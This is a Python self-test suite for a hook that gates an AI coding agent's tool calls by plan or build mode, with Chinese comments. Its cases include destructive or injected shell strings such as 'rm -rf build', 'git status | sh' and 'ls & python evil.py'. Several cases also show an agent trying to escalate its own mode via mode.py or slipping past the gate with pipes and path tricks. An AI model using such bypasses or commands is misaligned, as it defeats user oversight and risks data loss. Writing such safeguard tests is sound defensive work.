"""边界用例回归。这些不过，不许把 hook 装进宿主。

运行：python .agov/hook/selftest.py
退出码：0 全过 / 1 有失败
"""
from __future__ import annotations

import argparse
import contextlib
import errno
import io
import json
import os
import shutil
import sqlite3
import subprocess
import sys
import tempfile
import time
from concurrent.futures import ThreadPoolExecutor
from pathlib import Path
from threading import Barrier
from unittest.mock import patch

HERE = Path(__file__).resolve().parent
sys.path.insert(0, str(HERE))

import _common as C
import doctor
import fs_guard
import gate
import mode
import net_guard
import pending
import proc_guard
import script_effects as E
import sqlite_ro
import trigger_digest as TD

CASES = []
TMP = Path(tempfile.mkdtemp(prefix="agenthook-"))
WORK = Path(tempfile.mkdtemp(prefix="agenthook-work-"))
(WORK / "a_dir").mkdir(exist_ok=True)
(WORK / "file.txt").write_text("x", encoding="utf-8")

# 把状态目录重定向到临时目录，避免污染仓库
C.state_dir = lambda create=True: TMP


def case(name):
    def deco(fn):
        CASES.append((name, fn))
        return fn
    return deco


def eq(actual, expected, label=""):
    if actual != expected:
        raise AssertionError("%s 期望 %r，实际 %r" % (label, expected, actual))


# ------------------------------------------------------------------ 1-3 末词闸门

@case("1 末词 do → build")
def _():
    eq(mode.classify("帮我改这个 do"), "build")


@case("2 尾标点与大写 → plan")
def _():
    eq(mode.classify("do。"), "plan", "do。")
    eq(mode.classify("Do"), "plan", "Do")
    eq(mode.classify("DO"), "plan", "DO")


@case("3 代码块/空消息/无标记 → plan")
def _():
    eq(mode.classify("```\ndo\n```"), "plan", "末尾不是 do 标记")
    eq(mode.classify(""), "plan", "empty")
    eq(mode.classify("帮我看看"), "plan", "无 do")
    eq(mode.classify("不要 do"), "build", "do 只是开关，否定词不拦截")


# ------------------------------------------------------------------ 4-7 模式闸门

@case("4 plan 下写文件工具 → deny")
def _():
    code, rule, _, _ = gate.decide({"tool": "edit_file", "tool_input": {"path": "x.txt"}},
                                   mode="plan")
    eq(code, C.DENY, "code")
    eq(rule, "R-PLAN-WRITE", "rule")


@case("5 plan 下构建命令 → deny")
def _():
    for cmd in ("gradlew build", "./gradlew.bat lwjgl3:run", "gradle clean"):
        code, rule, _, _ = gate.decide({"tool": "bash", "command": cmd}, mode="plan")
        eq(code, C.DENY, cmd)
        eq(rule, "R-PLAN-CMD", cmd)


@case("6 plan 下 git 写操作 → deny")
def _():
    for cmd in ("git commit -m x", "git push", "git checkout -- a.txt", "git reset --hard"):
        code, _, _, _ = gate.decide({"tool": "bash", "command": cmd}, mode="plan")
        eq(code, C.DENY, cmd)


@case("7 plan 下依赖安装 → deny，资料访问默认放行")
def _():
    for cmd in ("pip install requests", "npm install", "git clone https://x"):
        code, _, _, _ = gate.decide({"tool": "bash", "command": cmd}, mode="plan")
        eq(code, C.DENY, cmd)
    for cmd in ("curl https://x", "curl -s http://127.0.0.1:8889/health"):
        code, rule, _, _ = gate.decide({"tool": "bash", "command": cmd}, mode="plan")
        eq(code, C.ALLOW, "%s -> %s" % (cmd, rule))


# ------------------------------------------------------------------ 8-9 删除红线

@case("8 删除：点名文件放行，目录/通配/递归拒绝")
def _():
    single = {"tool": "delete_file", "tool_input": {"path": str(WORK / "file.txt")}}
    eq(fs_guard.check(single), None, "点名文件应放行")

    r = fs_guard.check({"tool": "delete_file", "tool_input": {"path": str(WORK / "a_dir")}})
    eq(r[1], "R-FS-DIR", "目录")

    r = fs_guard.check({"tool": "bash", "command": "rm *.log"})
    eq(r[1], "R-FS-WILDCARD", "通配")

    r = fs_guard.check({"tool": "bash", "command": "rm -rf build"})
    eq(r[1], "R-FS-RECURSIVE", "递归")


@case("9 rm / del / Remove-Item 三种写法等价")
def _():
    for cmd in ("rm -r logs", "del /s /q logs", "Remove-Item -Recurse -Force logs"):
        r = fs_guard.check({"tool": "bash", "command": cmd})
        if not r:
            raise AssertionError("未识别删除写法: %s" % cmd)


# ------------------------------------------------------------------ 10-12 红线与状态

@case("10 授权后可下载")
def _():
    C.clear_modes()
    C.save_mode({"mode": "build", "ts": 9e18,
                 "session_id": "s1", "authorized_download": True})
    ev = {"tool": "bash", "command": "pip install requests", "session_id": "s1"}
    eq(net_guard.check(ev), None, "授权后放行")
    C.save_mode({"mode": "build", "ts": 9e18,
                 "session_id": "s1", "authorized_download": False})
    r = net_guard.check(ev)
    eq(r[1], "R-NET-NOAUTH", "未授权拒绝")
    C.clear_modes()


@case("11 状态缺失 / 未绑定会话 → 回落 plan")
def _():
    eq(gate.resolve_mode({}, C.DEFAULT_CONFIG)[0], "plan", "缺失")
    eq(gate.resolve_mode({"mode": "build", "ts": 9e18}, C.DEFAULT_CONFIG,
                         "s1")[0], "plan", "未绑定会话")
    st = {"mode": "build", "ts": 9e18, "session_id": "s1"}
    eq(gate.resolve_mode(st, C.DEFAULT_CONFIG, "s1")[0], "build", "有效")


@case("12 只读工具永远放行")
def _():
    for tool in ("read_file", "grep", "glob", "search_files", "list_dir"):
        code, _, _, _ = gate.decide({"tool": tool}, mode="plan")
        eq(code, C.ALLOW, tool)


# ------------------------------------------------------------------ 13-18 新增：失败面

@case("13 空事件 / 无工具名 → deny")
def _():
    code, rule, _, _ = gate.decide({}, mode="build")
    eq(code, C.DENY, "空事件")
    eq(rule, "R-GATE-NOEVENT", "rule")


@case("14 plan 下未知工具 → deny")
def _():
    code, rule, _, _ = gate.decide({"tool": "mystery_tool"}, mode="plan")
    eq(code, C.DENY, "未知工具")
    eq(rule, "R-PLAN-UNKNOWN", "rule")
    for m in ("plan", "build"):
        code, rule, _, _ = gate.decide(
            {"tool": "BrowserEvaluate",
             "tool_input": {"script": "return document.querySelectorAll('a').length > 0 && $x"}},
            mode=m)
        eq(code, C.ALLOW, "BrowserEvaluate @%s -> %s" % (m, rule))
    code, rule, _, _ = gate.decide(
        {"tool": "CustomEval", "tool_input": {"script": "return $x > 1"}},
        mode="build")
    eq(code, C.ALLOW, "非 shell script 字段不按命令解析 -> %s" % rule)
    code, rule, _, _ = gate.decide(
        {"tool": "CustomEval", "tool_input": {"script": "return $x > 1"}},
        mode="plan")
    eq(code, C.DENY, "plan 下未知工具仍拒")
    eq(rule, "R-PLAN-UNKNOWN", "rule")


@case("15 plan 下改受保护路径 → deny（防自我提权）")
def _():
    for cmd in ("python .agov/hook/mode.py set --msg 'x do'",
                "python .agov/hook/mode.py set --msg x do",
                "cd .agov/hook && python mode.py reset"):
        code, rule, _, _ = gate.decide({"tool": "run_command",
                                        "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.DENY, cmd)
        if rule not in ("R-PLAN-PROTECTED", "R-PLAN-SHELL", "R-PLAN-CMD",
                        "R-STATE-WRITE"):
            raise AssertionError("规则不符: %s -> %s" % (cmd, rule))

    code, rule, _, _ = gate.decide({"tool": "write_file",
                                    "tool_input": {"path": ".agov/state/mode.json"}},
                                   mode="plan")
    eq(rule, "R-PLAN-PROTECTED", "写 mode.json")


@case("16 plan 下只读 shell → allow")
def _():
    for cmd in ("git status", "ls -la", "grep -rn gate .", "cat README.md",
                "python .agov/docs/ai_doc.py --read-only list", "git log --oneline | head -5"):
        code, rule, _, _ = gate.decide({"tool": "run_command",
                                        "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.ALLOW, "%s -> %s" % (cmd, rule))


@case("17 plan 下 shell 写操作 → deny")
def _():
    for cmd in ("mv a b", "sed -i s/a/b/ f.txt", "echo hi > out.txt",
                "cat a | tee b.txt", "ls && rm -rf build", "python -c \"open('f','w')\"",
                "Set-Content -Path f.txt -Value x"):
        code, rule, _, _ = gate.decide({"tool": "run_command",
                                        "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.DENY, "%s -> %s" % (cmd, rule))


@case("18 脚本出错也阻塞（ERROR 必须是 2）")
def _():
    eq(C.ERROR, 2, "ERROR")
    eq(C.DENY, 2, "DENY")
    proc = subprocess.run([sys.executable, str(HERE / "gate.py")],
                          input="", capture_output=True, text=True,
                          env=dict(os.environ, AGENT_GOVERNANCE_STATE=str(TMP)))
    eq(proc.returncode, 2, "空 stdin 的退出码")

    audit_file = TMP / C.AUDIT_NAME
    rec = json.loads(audit_file.read_text(encoding="utf-8").strip().splitlines()[-1])
    eq(rec.get("host"), False, "手工调用不应标记为宿主")

    subprocess.run([sys.executable, str(HERE / "gate.py")],
                   input="", capture_output=True, text=True,
                   env=dict(os.environ, AGENT_GOVERNANCE_STATE=str(TMP), AGENT_GOVERNANCE_HOST="1"))
    rec = json.loads(audit_file.read_text(encoding="utf-8").strip().splitlines()[-1])
    eq(rec.get("host"), True, "宿主调用应标记")


# ------------------------------------------------------------------ 19-21 新增：登记与审计

@case("19 proc_guard 不谎报无 pid 的进程已退出")
def _():
    proc_guard._save([])
    proc_guard.record("npm run dev", 0)
    proc_guard.record("python -m http.server", os.getpid())
    items = proc_guard.pending()
    eq(len(items), 2, "条数")
    unknown = [i for i in items if i.get("alive") is None]
    eq(len(unknown), 1, "无 pid 的应为 None")
    alive = [i for i in items if i.get("alive") is True]
    eq(len(alive), 1, "当前进程应存活")
    proc_guard._save([])


@case("20 audit 记录 mode 与 rule")
def _():
    path = C.state_dir() / C.AUDIT_NAME
    if path.exists():
        path.unlink()
    C.audit({"tool": "bash", "mode": "plan", "decision": "deny", "rule": "R-PLAN-SHELL"})
    last = json.loads(path.read_text(encoding="utf-8").strip().splitlines()[-1])
    eq(last.get("mode"), "plan", "mode")
    eq(last.get("rule"), "R-PLAN-SHELL", "rule")


@case("21 受保护路径不误伤 .github")
def _():
    eq(C.hits_protected({"tool": "write_file",
                         "tool_input": {"path": ".github/workflows/ci.yml"}}), "", ".github")
    eq(C.hits_protected({"tool": "write_file",
                         "tool_input": {"path": ".agov/hook/gate.py"}}), ".agov/hook", "hook")


@case("22 宿主 stdin JSON 里取原话")
def _():
    import io
    old = sys.stdin
    try:
        sys.stdin = io.StringIO('{"hook_event_name":"UserPromptSubmit","prompt":"帮我改这个 do"}')
        eq(mode._prompt_from_stdin(), "帮我改这个 do", "正常")
        sys.stdin = io.StringIO("not-a-json")
        eq(mode._prompt_from_stdin(), "", "坏 JSON 应返回空")
        sys.stdin = io.StringIO('{"prompt":""}')
        eq(mode._prompt_from_stdin(), "", "空 prompt")
    finally:
        sys.stdin = old


@case("23 Trae 标准工具名映射")
def _():
    eq(gate.decide({"tool": "Write", "tool_input": {"file_path": "a.txt"}},
                   mode="plan")[0], C.DENY, "Write")
    eq(gate.decide({"tool": "Read", "tool_input": {"file_path": "a.txt"}},
                   mode="plan")[0], C.ALLOW, "Read")
    eq(gate.decide({"tool": "WebSearch", "tool_input": {"query": "x"}},
                   mode="plan")[0], C.ALLOW, "WebSearch")
    eq(gate.decide({"tool": "RunCommand", "tool_input": {"command": "git status"}},
                   mode="plan")[0], C.ALLOW, "RunCommand 只读")


@case("24 plan 下只读看受保护源码 → allow")
def _():
    for cmd in ("cat .agov/hook/gate.py", "grep -n deny .agov/hook/gate.py"):
        code, rule, _, _ = gate.decide({"tool": "run_command",
                                        "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.ALLOW, "%s -> %s" % (cmd, rule))


@case("25 plan 下诊断脚本放行，自提权仍拒")
def _():
    for cmd in ("py -3 .agov/hook/doctor.py", "py -3 .agov/hook/selftest.py"):
        code, rule, _, _ = gate.decide({"tool": "run_command",
                                        "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.ALLOW, "%s -> %s" % (cmd, rule))
    code, rule, _, _ = gate.decide(
        {"tool": "run_command",
         "tool_input": {"command": "py -3 .agov/hook/mode.py set --msg do"}}, mode="plan")
    eq(code, C.DENY, "自提权")
    eq(rule, "R-STATE-WRITE", "自提权规则")


@case("26 放行也写审计（doctor 的心跳）")
def _():
    audit_file = C.state_dir() / C.AUDIT_NAME
    if audit_file.exists():
        audit_file.unlink()
    subprocess.run([sys.executable, str(HERE / "gate.py")],
                   input='{"tool":"Read","tool_input":{"file_path":"x"},"session_id":"sess-x"}',
                   capture_output=True, text=True,
                   env=dict(os.environ, AGENT_GOVERNANCE_STATE=str(TMP), AGENT_GOVERNANCE_HOST="1"))
    rec = json.loads(audit_file.read_text(encoding="utf-8").strip().splitlines()[-1])
    eq(rec.get("decision"), "allow", "放行也要记")
    eq(rec.get("host"), True, "host 标记")
    eq(rec.get("session"), C.sha12("sess-x"), "会话指纹")


# ------------------------------------------------------------------ 27-29 授权生命周期

@case("27 build 不因时间过期（长任务不掉线）")
def _():
    old = {"mode": "build", "ts": time.time() - 86400, "session_id": "s1"}
    eq(gate.resolve_mode(old, C.DEFAULT_CONFIG, "s1")[0], "build", "一天前的授权仍有效")
    strict = dict(C.DEFAULT_CONFIG, mode_ttl_min=1)
    eq(gate.resolve_mode(old, strict, "s1")[0], "plan", "显式开启上限才过期")


@case("28 换会话不继承旧授权")
def _():
    st = {"mode": "build", "ts": time.time(), "session_id": "sess-a"}
    eq(gate.resolve_mode(st, C.DEFAULT_CONFIG, "sess-a")[0], "build", "同会话")
    mode_, rule = gate.resolve_mode(st, C.DEFAULT_CONFIG, "sess-b")
    eq(mode_, "plan", "换会话")
    eq(rule, "R-GATE-SESSION", "规则")
    eq(gate.resolve_mode(st, C.DEFAULT_CONFIG, "")[0], "plan", "缺失 session")


@case("29 下载授权不被下一条消息撤销")
def _():
    C.clear_modes()

    def run(args):
        with contextlib.redirect_stdout(io.StringIO()):
            mode.cmd_set(argparse.Namespace(**args))

    run({"msg": "装依赖 do", "stdin_json": False,
         "allow_download": True, "revoke_download": False})
    eq(C.load_mode(C.MANUAL_SESSION).get("authorized_download"), True, "首次授权")

    run({"msg": "接着干", "stdin_json": False,
         "allow_download": False, "revoke_download": False})
    eq(C.load_mode(C.MANUAL_SESSION).get("authorized_download"), True, "新消息不应撤销")
    eq(net_guard.check({"tool": "bash", "command": "pip install x"}), None, "仍可下载")

    run({"msg": "别下了", "stdin_json": False,
         "allow_download": False, "revoke_download": True})
    eq(C.load_mode(C.MANUAL_SESSION).get("authorized_download"), False, "显式撤销后才失效")
    C.clear_modes()


@case("30 ai_doc 只有 --read-only 形式算只读")
def _():
    with patch.object(E, "_docs_db_present", return_value=False):
        denied = ("python .agov/docs/ai_doc.py check",
                  "python .agov/docs/ai_doc.py check --verify",
                  "python .agov/docs/ai_doc.py list",
                  "python .agov/docs/ai_doc.py --read-only load --in x.sql")
        for cmd in denied:
            code, rule, _, _ = gate.decide({"tool": "run_command",
                                            "tool_input": {"command": cmd}}, mode="plan")
            eq(code, C.DENY, cmd)
        for cmd in ("python .agov/docs/ai_doc.py --read-only check",
                    "py -3 .agov/docs/ai_doc.py --read-only list",
                    "py -3 .agov/docs/ai_doc.py remap-anchor --map a=b --dry-run",
                    "py -3 .agov/docs/ai_doc.py --read-only remap-anchor --map a=b --dry-run"):
            code, rule, _, _ = gate.decide({"tool": "run_command",
                                            "tool_input": {"command": cmd}}, mode="plan")
            eq(code, C.ALLOW, "%s -> %s" % (cmd, rule))
        for cmd in ("py -3 .agov/docs/ai_doc.py remap-anchor --map a=b",
                    "py -3 .agov/docs/ai_doc.py --read-only remap-anchor --map a=b"):
            code, rule, _, _ = gate.decide({"tool": "run_command",
                                            "tool_input": {"command": cmd}}, mode="plan")
            eq(code, C.DENY, "%s -> %s" % (cmd, rule))
        code, rule, _, hint = gate.decide(
            {"tool": "run_command", "tool_input": {"command": "python .agov/docs/ai_doc.py check"}},
            mode="plan")
        eq(code, C.DENY, "docs.db 缺失时 ai_doc check 仍拒")
        if "--read-only check" not in hint:
            raise AssertionError("ai_doc check 被拒提示应含 --read-only check：%s" % hint)
    with patch.object(E, "_docs_db_present", return_value=True):
        for cmd in ("python .agov/docs/ai_doc.py check",
                    "py -3 .agov/docs/ai_doc.py check --doc D-001"):
            code, rule, _, _ = gate.decide({"tool": "run_command",
                                            "tool_input": {"command": cmd}}, mode="plan")
            eq(code, C.ALLOW, "docs.db 已存在时 check 判只读：%s -> %s" % (cmd, rule))
        code, rule, _, _ = gate.decide(
            {"tool": "run_command", "tool_input": {"command": "python .agov/docs/ai_doc.py check --verify"}},
            mode="plan")
        eq(code, C.DENY, "check --verify 仍拒")
        eq(rule, "R-STATE-WRITE", "check --verify 规则")


@case("31 内部异常也以退出码 2 阻塞（fail-closed）")
def _():
    bad = TMP / "not-a-dir.txt"
    bad.write_text("x", encoding="utf-8")
    proc = subprocess.run(
        [sys.executable, str(HERE / "gate.py")],
        input='{"tool":"Read","tool_input":{"file_path":"x"}}',
        capture_output=True, text=True,
        env=dict(os.environ, AGENT_GOVERNANCE_STATE=str(bad)))
    eq(proc.returncode, 2, "状态目录不可写的退出码")
    if "R-GATE-CRASH" not in (proc.stderr or ""):
        raise AssertionError("应输出 R-GATE-CRASH：%s" % (proc.stderr or ""))


@case("32 管道、命令替换与路径归一化不能绕过 plan")
def _():
    for cmd in ("git status | sh",
                "ls | python .agov//hook/mode.py set --msg do",
                "python .agov/./hook/mode.py set --msg do",
                "ls $(whoami)",
                "cat x `echo y`"):
        code, rule, _, _ = gate.decide({"tool": "run_command",
                                        "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.DENY, "%s -> %s" % (cmd, rule))


@case("33 git 写操作与输出文件被拒，只读子命令放行")
def _():
    for cmd in ("git branch -D main", "git branch new-branch",
                "git remote add origin https://x",
                "git remote remove origin",
                "git diff --output=x.patch"):
        code, rule, _, _ = gate.decide({"tool": "run_command",
                                        "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.DENY, "%s -> %s" % (cmd, rule))
    for cmd in ("git branch", "git branch -a", "git remote -v", "git diff HEAD~1",
                "git check-ignore -v a.txt", "git stash list", "git stash show",
                "git stash list --oneline"):
        code, rule, _, _ = gate.decide({"tool": "run_command",
                                        "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.ALLOW, "%s -> %s" % (cmd, rule))


@case("34 PowerShell 只读 cmdlet 管道放行")
def _():
    cmd = "Get-ChildItem -Force | Select-Object Mode,Length,Name"
    code, rule, _, _ = gate.decide({"tool": "run_command",
                                    "tool_input": {"command": cmd}}, mode="plan")
    eq(code, C.ALLOW, "%s -> %s" % (cmd, rule))
    for cmd in (
            "Get-ChildItem .agov/docs/export | ForEach-Object {Get-Content -Encoding UTF8 $_.FullName | Select-String \"^# \"}",
            "find editor -name \"*.java\" | xargs wc -l | sort -n | tail -30",
            "javap -cp x.jar -c com.A | sed -n 1,5p",
            "git check-ignore -v a.txt"):
        code, rule, _, _ = gate.decide({"tool": "run_command",
                                        "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.ALLOW, "%s -> %s" % (cmd, rule))
    for cmd in ("ForEach-Object {Remove-Item a.txt}",
                "xargs rm -f",
                "find . -name x | xargs rm"):
        code, rule, _, _ = gate.decide({"tool": "run_command",
                                        "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.DENY, "%s -> %s" % (cmd, rule))
    for cmd in ("(Get-ChildItem assets\\tile -File).Count",
                "@(Get-ChildItem x).Count",
                "(Get-ChildItem x | Measure-Object).Count",
                "(Get-ChildItem x).FullName",
                "Get-ChildItem x | Measure-Object | Select-Object -ExpandProperty Count",
                "$x = (Get-ChildItem x).Count",
                "$items.Count",
                "netstat -ano | findstr :8889"):
        code, rule, _, _ = gate.decide({"tool": "run_command",
                                        "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.ALLOW, "PowerShell 括号/属性表达式应放行 %s -> %s" % (cmd, rule))
    for cmd in ("(Get-ChildItem x).Delete()",
                "(Remove-Item x)",
                "(Get-ChildItem x).FullName | Remove-Item",
                "(Get-ChildItem x; Remove-Item y)",
                "@(Get-ChildItem x).Where({ $_ -ne 1 }).Delete()",
                "$x = (Get-ChildItem x).Delete()"):
        code, rule, _, _ = gate.decide({"tool": "run_command",
                                        "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.DENY, "括号内非只读/方法调用仍拒 %s -> %s" % (cmd, rule))


@case("35 do 支持中文句读分隔与 /do，只认末词标记")
def _():
    eq(mode.classify("优化。do"), "build", "优化。do")
    eq(mode.classify("优化，do"), "build", "优化，do")
    eq(mode.classify("优化 /do"), "build", "优化 /do")
    eq(mode.classify("/do"), "build", "/do")
    eq(mode.classify("What should I do"), "build", "末词标记即开关")
    eq(mode.classify("How do I do"), "build", "末词标记即开关")
    eq(mode.classify("swarm it。do"), "build", "swarm it。do")
    eq(mode.classify("swarm it do"), "build", "swarm it do")
    eq(mode.classify("swarm it /do"), "build", "swarm it /do")
    eq(mode.classify("不要do"), "plan", "do 前须独立分隔")
    eq(mode.classify("do。"), "plan", "do。")


@case("36 read/get_ 前缀不再误判为只读工具")
def _():
    eq(C.classify_tool("get_or_create_file"), "write", "含 create")
    eq(C.classify_tool("ReadAndWrite"), "write", "含 write")
    eq(C.classify_tool("get_item_view"), "unknown", "仅前缀不命中")
    for tool in ("get_or_create_file", "ReadAndWrite", "get_item_view"):
        code, _, _, _ = gate.decide({"tool": tool, "tool_input": {"path": "a.txt"}},
                                    mode="plan")
        eq(code, C.DENY, tool)


@case("37 下载授权不跨会话继承")
def _():
    C.clear_modes()
    C.save_mode({"mode": "build", "session_id": "sess-a",
                 "authorized_download": True, "ts": time.time()})
    eq(net_guard.check({"tool": "bash", "command": "pip install requests",
                        "session_id": "sess-a"}), None, "同会话有效")
    r = net_guard.check({"tool": "bash", "command": "pip install requests",
                         "session_id": "sess-b"})
    eq(r[1] if r else None, "R-NET-NOAUTH", "换会话应失效")

    old = sys.stdin
    try:
        sys.stdin = io.StringIO(json.dumps(
            {"prompt": "接着干 do", "session_id": "sess-b"}))
        with contextlib.redirect_stdout(io.StringIO()):
            mode.cmd_set(argparse.Namespace(
                msg=None, stdin_json=True, allow_download=False,
                revoke_download=False))
    finally:
        sys.stdin = old
    st_b = C.load_mode("sess-b")
    eq(st_b.get("session_id"), "sess-b", "会话已切换")
    eq(st_b.get("authorized_download"), False, "换会话后下载授权清零")
    st_a = C.load_mode("sess-a")
    eq(st_a.get("mode"), "build", "sess-b 的消息不覆盖 sess-a")
    eq(st_a.get("authorized_download"), True, "sess-a 下载授权保留")
    C.clear_modes()


@case("38 build 下治理文件仍只读")
def _():
    cases = (
        {"tool": "write_file", "tool_input": {"path": ".agov/hook/gate.py"}},
        {"tool": "edit_file", "tool_input": {"path": ".agov/state/mode.json"}},
        {"tool": "run_command",
         "tool_input": {"command": "python .agov/hook/mode.py set --msg 'x do' --allow-download"}},
        {"tool": "run_command",
         "tool_input": {"command": "python .agov/hook/mode.py set --msg do"}},
    )
    for ev in cases:
        code, rule, _, _ = gate.decide(ev, mode="build")
        eq(code, C.DENY, str(ev))
        if rule not in ("R-PROTECTED", "R-PLAN-PROTECTED", "R-STATE-WRITE"):
            raise AssertionError("规则不符: %s" % rule)

    code, rule, _, _ = gate.decide(
        {"tool": "run_command",
         "tool_input": {"command": "py -3 .agov/hook/doctor.py --stats"}},
        mode="build")
    eq(code, C.ALLOW, "只读诊断应放行: %s" % rule)
    code, rule, _, _ = gate.decide(
        {"tool": "write_file", "tool_input": {"path": ".agov/docs/note.txt"}},
        mode="build")
    eq(code, C.ALLOW, "非治理路径放行")


@case("39 单 & 分段与引号内管道")
def _():
    for cmd in ("ls & python evil.py", "ls & rm single.txt",
                "git status | sh", "cat 'unclosed"):
        code, rule, _, _ = gate.decide(
            {"tool": "run_command", "tool_input": {"command": cmd}}, mode="plan")
        eq(code, C.DENY, "%s -> %s" % (cmd, rule))
    code, rule, _, _ = gate.decide(
        {"tool": "run_command",
         "tool_input": {"command": 'git log --grep="a|b"'}}, mode="plan")
    eq(code, C.ALLOW, "引号内管道应放行: %s" % rule)


@case("40 未绑定/缺失会话回落 plan 且不授权下载")
def _():
    m, rule = gate.resolve_mode(
        {"mode": "build", "ts": time.time()}, C.DEFAULT_CONFIG, "sess-a")
    eq(m, "plan", "未绑定会话")
    eq(rule, "R-GATE-NOSESSION", "规则")
    m, rule = gate.resolve_mode(
        {"mode": "build", "ts": time.time(), "session_id": "sess-a"},
        C.DEFAULT_CONFIG, "")
    eq(m, "plan", "事件缺会话")

    C.clear_modes()
    C.save_mode({"mode": "build", "session_id": "sess-a", "ts": time.time()})
    old = sys.stdin
    try:
        sys.stdin = io.StringIO(json.dumps({"prompt": "干活 do"}))
        with contextlib.redirect_stdout(io.StringIO()):
            mode.cmd_set(argparse.Namespace(
                msg=None, stdin_json=True, allow_download=True,
                revoke_download=False))
    finally:
        sys.stdin = old
    eq(C.load_mode("sess-a").get("mode"), "build", "无会话消息不覆盖其它会话")
    eq(C.load_mode(C.MANUAL_SESSION), {}, "无会话消息不写 manual 槽")
    eq(C.effective_mode("").get("mode", "plan"), "plan", "无会话事件按 plan")
    eq(len(C.list_modes()), 1, "槽数量不变")

    C.clear_modes()
    C.save_json(C.mode_path("sess-a"),
                {"mode": "build", "session_id": "",
                 "authorized_download": True, "ts": time.time()})
    r = net_guard.check({"tool": "bash", "command": "pip install requests",
                         "session_id": "sess-a"})
    eq(r[1] if r else None, "R-NET-NOAUTH", "未绑定下载授权无效")
    C.clear_modes()


@case("41 Windows 路径写法放行，成对中文引号不阻止 build")
def _():
    for cmd in (r"py -3 .agov\hook\selftest.py",
                r"py -3 .\.agov\hook\doctor.py",
                r'py -3 ".agov\hook\selftest.py"',
                r"py -3 C:\work\test-man\.agov\hook\selftest.py"):
        for m in ("plan", "build"):
            code, rule, _, _ = gate.decide(
                {"tool": "run_command", "tool_input": {"command": cmd}},
                mode=m)
            eq(code, C.ALLOW, "%s (%s) -> %s" % (cmd, m, rule))

    code, rule, _, _ = gate.decide(
        {"tool": "run_command",
         "tool_input": {"command": r"py -3 .agov\hook\mode.py set --msg do"}},
        mode="build")
    eq(code, C.DENY, "mode.py 仍应被拒")

    eq(mode.classify('修复“"C:\\tmp"” do'), "build", "引号不再拦截")
    eq(mode.classify("优化“说明 do"), "build", "未闭合引号不再拦截")


@case("42 Shell 复合只读命令与 PowerShell 输出命令放行")
def _():
    cmds = (
        'py -3 .agov/hook/selftest.py; Write-Output "EXIT_CODE=$LASTEXITCODE"',
        r"Set-Location C:\work\test-man; py -3 .agov\hook\selftest.py",
        "py -3 .agov/hook/selftest.py 2>&1",
    )
    for cmd in cmds:
        for m in ("plan", "build"):
            code, rule, _, _ = gate.decide(
                {"tool": "Shell", "tool_input": {"command": cmd}}, mode=m)
            eq(code, C.ALLOW, "%s (%s) -> %s" % (cmd, m, rule))

    # 复合命令：删除普通单文件允许（删除红线只管目录/通配/递归/受保护）；写受保护路径仍拒
    code, rule, _, _ = gate.decide(
        {"tool": "Shell",
         "tool_input": {"command": "py -3 .agov/hook/selftest.py; Remove-Item x"}},
        mode="build")
    eq(code, C.ALLOW, "复合命令删普通单文件应放行: %s" % rule)
    code, rule, _, _ = gate.decide(
        {"tool": "Shell",
         "tool_input": {"command": "py -3 .agov/hook/selftest.py; Remove-Item .agov/hook/gate.py"}},
        mode="build")
    eq(code, C.DENY, "复合命令写受保护路径仍应被拒")
    eq(rule, "R-PROTECTED", "受保护规则")


@case("43 非文件写工具 plan 放行，委托类默认允许并继承模式")
def _():
    for tool in ("AskUserQuestion", "new_context", "TodoWrite", "ToolSearch", "Glob",
                 "search_plugins", "suggest_plugin_install"):
        code, rule, _, _ = gate.decide({"tool": tool, "tool_input": {}}, mode="plan")
        eq(code, C.ALLOW, "%s -> %s" % (tool, rule))
    for tool in ("Agent", "subagent", "DeferExecuteTool", "SendMessage"):
        code, rule, _, _ = gate.decide({"tool": tool, "tool_input": {}}, mode="plan")
        eq(code, C.ALLOW, "%s -> %s" % (tool, rule))
    # subagent（pi 宿主工具名）归委托类：默认放行并继承会话模式（D-053）
    eq(C.classify_tool("subagent", {}), "delegate", "subagent delegate")
    code, rule, _, _ = gate.decide({"tool": "subagent", "tool_input": {}}, mode="plan")
    eq(code, C.ALLOW, "subagent plan -> %s" % rule)
    code, rule, _, _ = gate.decide({"tool": "subagent", "tool_input": {}}, mode="build")
    eq(code, C.ALLOW, "subagent build -> %s" % rule)
    cfg = {**C.DEFAULT_CONFIG, "readonly_tools": ["my_expert_panel"]}
    code, rule, _, _ = gate.decide({"tool": "my_expert_panel", "tool_input": {}},
                                   mode="plan", config=cfg)
    eq(code, C.ALLOW, "readonly_tools -> %s" % rule)
    cfg = {**C.DEFAULT_CONFIG, "delegate_readonly_adapters": ["manual"]}
    for tool in ("Agent", "DeferExecuteTool"):
        code, rule, _, _ = gate.decide({"tool": tool, "tool_input": {}},
                                       mode="plan", config=cfg)
        eq(code, C.ALLOW, "%s 已验证适配器 -> %s" % (tool, rule))
    code, rule, _, _ = gate.decide({"tool": "mcp__x__y", "tool_input": {}}, mode="plan")
    eq(code, C.DENY, "未知 mcp 仍拒")
    # readonly_tools 不能降级已知 write/shell/delegate 工具
    cfg = {**C.DEFAULT_CONFIG,
           "readonly_tools": ["Write", "my_write_tool", "Bash", "Agent"]}
    for tool in ("Write", "my_write_tool"):
        code, rule, _, _ = gate.decide({"tool": tool, "tool_input": {}},
                                       mode="plan", config=cfg)
        eq(code, C.DENY, "readonly_tools 不应降级写工具 %s" % tool)
    code, rule, _, _ = gate.decide({"tool": "Bash", "tool_input": {"command": "touch x.txt"}},
                                   mode="plan", config=cfg)
    eq(code, C.DENY, "readonly_tools 不应降级 shell")
    code, rule, _, _ = gate.decide({"tool": "Agent", "tool_input": {}},
                                   mode="plan", config=cfg)
    eq(code, C.ALLOW, "Agent 默认允许，readonly_tools 不改变委托类默认放行")

    # T-047/T-049/T-050：LIMITS 单一真源、config limits 覆盖、非法回退与超限报错
    expected = {
        "cmd_audit_max": 200, "reason_audit_max": 300, "reason_hint_max": 500,
        "feedback_cmd_max": 4000, "brief_max": 400, "pending_max_open": 100,
        "pending_max_text": 2000, "pending_max_target": 300,
        "mode_max_slots": 100, "audit_max_bytes": 2 * 1024 * 1024,
